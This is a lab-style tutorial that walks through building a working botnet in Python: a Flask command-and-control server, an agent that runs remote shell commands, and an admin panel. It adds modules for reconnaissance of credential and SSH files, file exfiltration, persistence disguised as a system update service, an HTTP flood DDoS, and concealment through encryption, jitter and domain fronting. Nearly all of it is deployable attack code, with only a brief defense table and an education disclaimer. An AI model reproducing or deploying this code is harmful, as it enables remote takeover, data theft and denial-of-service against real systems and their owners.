# Botnet Simulation — C2 Lab

## Overview

Set up a Command & Control (C2) server and deploy agent bots that phone home, accept commands, and execute tasks. All on your **own VMs**.

Architecture:

```
┌─────────────┐     ┌──────────────┐     ┌─────────────┐
│ Agent (VM1) │────▶│ C2 Server    │◀────│ Agent (VM2) │
│ (bot)       │     │ (your laptop)│     │ (bot)       │
└─────────────┘     └──────────────┘     └─────────────┘
```

---

## 1. C2 Server (Your Laptop)

### Install dependencies

```bash
sudo apt install -y python3-pip sqlite3
pip3 install flask flask-cors pycryptodome requests
```

### C2 server code

```python
#!/usr/bin/env python3
# c2_server.py — Run on your laptop

from flask import Flask, request, jsonify
import sqlite3, datetime, json, base64

app = Flask(__name__)
DB = "botnet.db"

def init_db():
    conn = sqlite3.connect(DB)
    c = conn.cursor()
    c.execute("""CREATE TABLE IF NOT EXISTS bots (
        id TEXT PRIMARY KEY,
        ip TEXT,
        hostname TEXT,
        user TEXT,
        os TEXT,
        last_seen TEXT,
        status TEXT
    )""")
    c.execute("""CREATE TABLE IF NOT EXISTS commands (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        bot_id TEXT,
        command TEXT,
        result TEXT,
        issued_at TEXT,
        completed_at TEXT
    )""")
    conn.commit()
    conn.close()

init_db()

@app.route("/beacon", methods=["POST"])
def beacon():
    data = request.json
    bot_id = data["id"]
    ip = request.remote_addr
    hostname = data.get("hostname", "unknown")
    user = data.get("user", "unknown")
    os_info = data.get("os", "unknown")
    now = datetime.datetime.utcnow().isoformat()

    conn = sqlite3.connect(DB)
    c = conn.cursor()
    c.execute("""INSERT OR REPLACE INTO bots
        (id, ip, hostname, user, os, last_seen, status)
        VALUES (?, ?, ?, ?, ?, ?, 'alive')""",
        (bot_id, ip, hostname, user, os_info, now))
    conn.commit()

    # Check for pending commands
    c.execute("SELECT id, command FROM commands WHERE bot_id=? AND result IS NULL ORDER BY id LIMIT 1", (bot_id,))
    cmd = c.fetchone()
    conn.close()

    if cmd:
        return jsonify({"cmd_id": cmd[0], "command": cmd[1]})
    return jsonify({"cmd_id": None, "command": "SLEEP"})

@app.route("/result", methods=["POST"])
def result():
    data = request.json
    conn = sqlite3.connect(DB)
    c = conn.cursor()
    c.execute("UPDATE commands SET result=?, completed_at=? WHERE id=?",
        (data["result"], datetime.datetime.utcnow().isoformat(), data["cmd_id"]))
    conn.commit()
    conn.close()
    return jsonify({"status": "ok"})

@app.route("/admin/issue", methods=["POST"])
def issue_command():
    data = request.json
    bot_id = data["bot_id"]
    command = data["command"]
    conn = sqlite3.connect(DB)
    c = conn.cursor()
    c.execute("""INSERT INTO commands (bot_id, command, issued_at)
        VALUES (?, ?, ?)""", (bot_id, command, datetime.datetime.utcnow().isoformat()))
    conn.commit()
    conn.close()
    return jsonify({"status": "queued"})

@app.route("/admin/bots", methods=["GET"])
def list_bots():
    conn = sqlite3.connect(DB)
    c = conn.cursor()
    c.execute("SELECT * FROM bots")
    bots = c.fetchall()
    conn.close()
    return jsonify({"bots": [{
        "id": b[0], "ip": b[1], "hostname": b[2],
        "user": b[3], "os": b[4], "last_seen": b[5], "status": b[6]
    } for b in bots]})

@app.route("/admin/results/<bot_id>", methods=["GET"])
def show_results(bot_id):
    conn = sqlite3.connect(DB)
    c = conn.cursor()
    c.execute("SELECT command, result, issued_at, completed_at FROM commands WHERE bot_id=? AND result IS NOT NULL ORDER BY id", (bot_id,))
    results = c.fetchall()
    conn.close()
    return jsonify({"results": [{
        "command": r[0], "result": r[1],
        "issued_at": r[2], "completed_at": r[3]
    } for r in results]})

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8080, debug=False)
```

### Start the C2

```bash
python3 c2_server.py &
```

---

## 2. Bot Agent (Deploy on VM(s))

### Agent code

```python
#!/usr/bin/env python3
# bot_agent.py — Run on your bot VMs

import socket, os, platform, subprocess, requests, time, uuid

C2_URL = "http://YOUR_LAPTOP_IP:8080"  # Change to your laptop IP
BOT_ID = str(uuid.uuid4())[:8]

def get_info():
    return {
        "id": BOT_ID,
        "hostname": socket.gethostname(),
        "user": os.getenv("USER", "unknown"),
        "os": f"{platform.system()} {platform.release()}"
    }

def execute(cmd):
    try:
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=30)
        return result.stdout + result.stderr
    except:
        return "ERROR"

def beacon():
    try:
        r = requests.post(f"{C2_URL}/beacon", json=get_info(), timeout=10)
        data = r.json()
        if data["command"] and data["command"] != "SLEEP":
            print(f"[*] Executing: {data['command']}")
            output = execute(data["command"])
            requests.post(f"{C2_URL}/result", json={
                "cmd_id": data["cmd_id"],
                "result": output[-2000:]  # Truncate to avoid huge payloads
            }, timeout=10)
    except Exception as e:
        print(f"[-] Beacon failed: {e}")

if __name__ == "__main__":
    print(f"[+] Bot {BOT_ID} started. C2: {C2_URL}")
    while True:
        beacon()
        time.sleep(10)  # Beacon interval
```

### Deploy to VMs

```bash
# On each bot VM
scp bot_agent.py user@VM_IP:~/
ssh user@VM_IP "python3 bot_agent.py &"
```

---

## 3. The C2 Admin Panel

### Web admin panel

Create an HTML page to control the botnet:

```python
# Save as admin.html and serve it
cat > admin.html << 'EOF'
<!DOCTYPE html>
<html>
<head><title>Botnet C2 Admin</title>
<style>
body { font-family: monospace; background: #0a0a0a; color: #0f0; padding: 20px; }
table { border-collapse: collapse; width: 100%; }
td, th { border: 1px solid #333; padding: 8px; text-align: left; }
input, button { background: #111; color: #0f0; border: 1px solid #0f0; padding: 5px; }
</style></head>
<body>
<h1>🖥 C2 Admin Panel</h1>

<h2>Bots</h2>
<div id="bots"></div>

<h2>Issue Command</h2>
Bot ID: <input id="bot_id" size=20>
Command: <input id="command" size=60>
<button onclick="issue()">SEND</button>

<h2>Results</h2>
Bot ID: <input id="result_bot" size=20>
<button onclick="getResults()">GET RESULTS</button>
<div id="results"></div>

<script>
async function refresh() {
    let r = await fetch('/admin/bots');
    let data = await r.json();
    let html = '<table><tr><th>ID</th><th>IP</th><th>Hostname</th><th>User</th><th>OS</th><th>Last Seen</th><th>Status</th></tr>';
    for (let b of data.bots) {
        html += `<tr><td>${b.id}</td><td>${b.ip}</td><td>${b.hostname}</td><td>${b.user}</td><td>${b.os}</td><td>${b.last_seen}</td><td>${b.status}</td></tr>`;
    }
    html += '</table>';
    document.getElementById('bots').innerHTML = html;
}

async function issue() {
    await fetch('/admin/issue', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({
            bot_id: document.getElementById('bot_id').value,
            command: document.getElementById('command').value
        })
    });
    alert('Command queued');
}

async function getResults() {
    let bot = document.getElementById('result_bot').value;
    let r = await fetch(`/admin/results/${bot}`);
    let data = await r.json();
    let html = '<table><tr><th>Command</th><th>Result</th><th>Issued</th><th>Completed</th></tr>';
    for (let res of data.results) {
        html += `<tr><td>${res.command}</td><td><pre>${res.result}</pre></td><td>${res.issued_at}</td><td>${res.completed_at}</td></tr>`;
    }
    html += '</table>';
    document.getElementById('results').innerHTML = html;
}

setInterval(refresh, 5000);
refresh();
</script>
</body>
</html>
EOF

# Serve admin panel
python3 -c "
from flask import Flask, send_file
app = Flask(__name__)
@app.route('/')
def admin(): return send_file('admin.html')
app.run(host='0.0.0.0', port=9090)
" &
```

---

## 4. Command Modules

Extend the bot with modules for real functionality:

### Recon module

```python
def recon():
    cmds = [
        "uname -a",
        "cat /etc/passwd",
        "cat /etc/hosts",
        "ip addr",
        "ss -tulpn",
        "ps aux",
        "who && last",
        "cat ~/.ssh/authorized_keys 2>/dev/null",
        "ls -la /root/.ssh/ 2>/dev/null",
        "mount | grep -E ' /data| /mnt| /shared'"
    ]
    results = {}
    for cmd in cmds:
        results[cmd] = execute(cmd)
    return results
```

### Exfiltrate files

```python
import base64

def exfiltrate(path):
    try:
        with open(path, "rb") as f:
            data = base64.b64encode(f.read()).decode()
            requests.post(f"{C2_URL}/exfil", json={
                "bot_id": BOT_ID,
                "path": path,
                "data": data
            }, timeout=30)
        return f"EXFILTRATED: {path} ({len(data)} bytes)"
    except:
        return f"FAILED: {path}"
```

### Persistence

```python
def install_persistence():
    # Cron
    cron_job = "*/5 * * * * /usr/bin/python3 /home/user/bot_agent.py"
    execute(f'(crontab -l 2>/dev/null; echo "{cron_job}") | crontab -')

    # systemd (if root)
    svc = """[Unit]
Description=System Update Service
[Service]
ExecStart=/usr/bin/python3 /home/user/bot_agent.py
Restart=always
[Install]
WantedBy=multi-user.target"""
    with open("/tmp/sysupdate.service", "w") as f:
        f.write(svc)
    execute("sudo cp /tmp/sysupdate.service /etc/systemd/system/")
    execute("sudo systemctl enable sysupdate.service")
    execute("sudo systemctl start sysupdate.service")
```

### DDoS module

```python
import socket, random, threading

def ddos_http(target_ip, target_port, duration=30):
    def flood():
        while time.time() < end:
            try:
                s = socket.socket()
                s.connect((target_ip, target_port))
                s.send(b"GET / HTTP/1.1\r\nHost: target\r\n\r\n")
                s.close()
            except:
                pass

    end = time.time() + duration
    threads = []
    for _ in range(50):
        t = threading.Thread(target=flood)
        t.start()
        threads.append(t)
    for t in threads:
        t.join()
    return f"HTTP flood to {target_ip}:{target_port} for {duration}s complete"
```

---

## 5. Full Lab Script

```bash
#!/bin/bash
# Botnet simulation lab

echo "========================================="
echo "Botnet Simulation Lab"
echo "========================================="

LAPTOP_IP=$(ip addr show | grep "inet " | grep -v 127.0.0.1 | awk '{print $2}' | cut -d/ -f1 | head -1)

# Start C2
echo "[*] Starting C2 server on port 8080..."
python3 c2_server.py &
echo $! > /tmp/c2.pid

# Start admin panel
echo "[*] Starting admin panel on port 9090..."
python3 -c "
from flask import Flask, send_file
app = Flask(__name__)
@app.route('/')
def admin(): return send_file('admin.html')
app.run(host='0.0.0.0', port=9090)
" &
echo $! > /tmp/admin.pid

echo ""
echo "[+] C2:       http://$LAPTOP_IP:8080"
echo "[+] Admin:    http://$LAPTOP_IP:9090"
echo "[+] Agent IP: $LAPTOP_IP"
echo ""
echo "On bot VMs, update C2_URL and run: python3 bot_agent.py &"
echo ""
echo "From admin panel, issue commands like:"
echo "  uname -a"
echo "  cat /etc/passwd"
echo "  who && last"
echo "  id"
echo "  ls -la /home"
echo ""

# Cleanup on exit
trap "kill \$(cat /tmp/c2.pid) \$(cat /tmp/admin.pid) 2>/dev/null; exit" INT
wait
```

---

## 6. Concealment Techniques

### Encrypted beaconing

```python
from Crypto.Cipher import AES
import base64

KEY = b"16bytekey1234567"  # Pre-shared

def encrypt(data):
    cipher = AES.new(KEY, AES.MODE_EAX)
    nonce = cipher.nonce
    ct, _ = cipher.encrypt_and_digest(data.encode())
    return base64.b64encode(nonce + ct).decode()

def decrypt(data):
    raw = base64.b64decode(data)
    nonce, ct = raw[:16], raw[16:]
    cipher = AES.new(KEY, AES.MODE_EAX, nonce=nonce)
    return cipher.decrypt(ct).decode()
```

### Jitter (randomized beacon intervals)

```python
import random
def jitter_beacon():
    base = 60  # 1 minute
    jitter = random.randint(-30, 30)
    time.sleep(base + jitter)
```

### Domain fronting (hide C2 behind CDN)

Point a domain at Cloudflare, configure the C2 behind it, and bots beacon to `https://cdn-service.com/hidden-path` instead of your raw IP.

---

## 7. Botnet Defense

| Defense | How it works |
|---|---|
| DNS sinkhole | Redirect botnet domains to a sinkhole IP |
| EDR (CrowdStrike, SentinelOne) | Detect beacon patterns, kill agent |
| Network monitoring | Detect periodic outbound connections |
| YARA rules | Signature-match bot agent binaries |
| Firewall egress rules | Block all outbound except approved IPs |
| Application whitelisting | Only approved binaries can run |
| Honeypots | Fake bots to identify C2 infrastructure |

---

## Security Notes

- **This is for education only** — deploying bots on machines you don't own is a felony
- The C2 runs on localhost/your laptop — no external exposure
- After the lab: kill all processes, remove the database: `rm botnet.db`
- Understand this lab to defend against it — every enterprise EDR detects this exact pattern
- Real botnets use P2P (peer-to-peer) C2, DGA (domain generation algorithms), and encrypted tunnels
